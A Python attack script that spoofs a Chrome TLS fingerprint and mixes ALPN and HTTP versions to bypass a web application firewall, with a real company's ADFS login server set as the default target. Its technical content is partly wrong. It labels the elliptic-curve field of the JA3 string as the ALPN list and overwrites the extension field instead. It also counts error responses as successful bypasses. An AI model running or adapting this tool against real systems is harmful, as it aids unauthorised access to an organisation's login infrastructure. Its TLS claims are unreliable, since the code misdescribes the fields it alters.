#!/usr/bin/env python3
"""
JA3 Spoofing + ALPN Protocol Confusion (Advanced)
-------------------------------------------------
Purpose: Spoof Chrome JA3 and test various ALPN payloads and
         HTTP version confusions to bypass WAF L7 inspection.
Authorized testing only!
"""

import argparse
import sys
from curl_cffi import requests

def run_test(target, host, port, test_name, alpn_override=None, http_version="v2"):
    url = f"https://{host}:{port}/"
    
    print(f"\n[*] Running Test: {test_name}")
    print(f"    -> Forced HTTP Version: {http_version.upper()}")
    if alpn_override:
        print(f"    -> Custom ALPN Override: {alpn_override}")

    # Chrome 120-ன் அடிப்படை JA3
    # ALPN பகுதி (3வது பாகம்): 29-23-24 (h2, http/1.1, http/1.0)
    base_ja3 = "771,4865-4866-4867-49195-49199-49196-49200-52393-52392-49171-49172-156-157-47-53,0-23-65281-10-11-35-16-5-13-18-51-45-43-27-17513,29-23-24,0"
    
    # ALPN Override செய்யப்பட்டால், JA3-ஐ மாற்று
    if alpn_override:
        parts = base_ja3.split(",")
        # ALPN Hex Codes: h2=32, http/1.1=68-74-74-70-2f-31-2e-31, h2c=68-32-63
        # foo,bar=66-6f-6f-62-61-72
        parts[2] = alpn_override
        custom_ja3 = ",".join(parts)
    else:
        custom_ja3 = base_ja3

    try:
        # curl_cffi-ல் Request அனுப்புதல்
        response = requests.get(
            url,
            headers={
                "Host": host,
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
            },
            impersonate="chrome120",        # Real Chrome JA3
            ja3=custom_ja3,                 # Override with Custom ALPN
            http_version=http_version,      # Force HTTP/1.1 or HTTP/2
            resolve={host: target},         # SNI mapping to IP
            verify=False,
            timeout=5,
            allow_redirects=False
        )
        
        print(f"    [+] HTTP Response: {response.status_code}")
        
        if response.status_code in [200, 400, 401, 500]:
            print("    🎉 SUCCESS! WAF Bypassed. The request reached ADFS.")
            if response.text:
                print(f"    [*] Response Body (first 100 chars): {response.text[:100].strip()}")
        elif response.status_code == 403:
            print("    ❌ WAF Blocked (403 Forbidden).")
            
    except Exception as e:
        print(f"    [!] Connection failed: {e}")
        print("        (Possible WAF RST or TLS handshake failure)")

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-t", "--target", required=True, help="Target IP")
    ap.add_argument("-H", "--host", default="adfs.spacex.com", help="SNI / Host")
    ap.add_argument("-p", "--port", type=int, default=443)
    args = ap.parse_args()

    print("""
╔══════════════════════════════════════════════════════════════╗
║  JA3 + ALPN Confusion Tester (Real Chrome)                   ║
╚══════════════════════════════════════════════════════════════╝
""")

    # --- Test Cases ---

    # 1. Baseline: சாதாரண நிலை (ALPN=h2, HTTP/2)
    run_test(args.target, args.host, args.port, 
             "Baseline (ALPN=h2, Payload=h2)", 
             alpn_override=None, 
             http_version="v2")

    # 2. Protocol Confusion: ALPN=h2, ஆனால் Payload=HTTP/1.1
    # இதுதான் மிக முக்கியமான Bypass முயற்சி.
    run_test(args.target, args.host, args.port, 
             "Confusion (ALPN=h2, Payload=HTTP/1.1)", 
             alpn_override=None, 
             http_version="v1")

    # 3. Reverse Confusion: ALPN=http/1.1, ஆனால் Payload=h2
    # ALPN-ஐ http/1.1 (23) ஆக மட்டும் மாற்றுகிறோம்.
    run_test(args.target, args.host, args.port, 
             "Reverse Confusion (ALPN=http/1.1, Payload=h2)", 
             alpn_override="23", 
             http_version="v2")

    # 4. h2c (Cleartext HTTP/2) Bypass
    # ALPN-ஐ h2c (68-32-63) ஆக மாற்றுகிறோம்.
    run_test(args.target, args.host, args.port, 
             "h2c ALPN Bypass", 
             alpn_override="68-32-63", 
             http_version="v1")

    # 5. Custom Malformed ALPN (foo, bar)
    # WAF-க்கு இது புரியாது. ஆனால் Backend-க்கு HTTP/1.1 Payload போகும்.
    run_test(args.target, args.host, args.port, 
             "Custom ALPN (foo,bar)", 
             alpn_override="66-6f-6f-62-61-72", 
             http_version="v1")

if __name__ == "__main__":
    main()
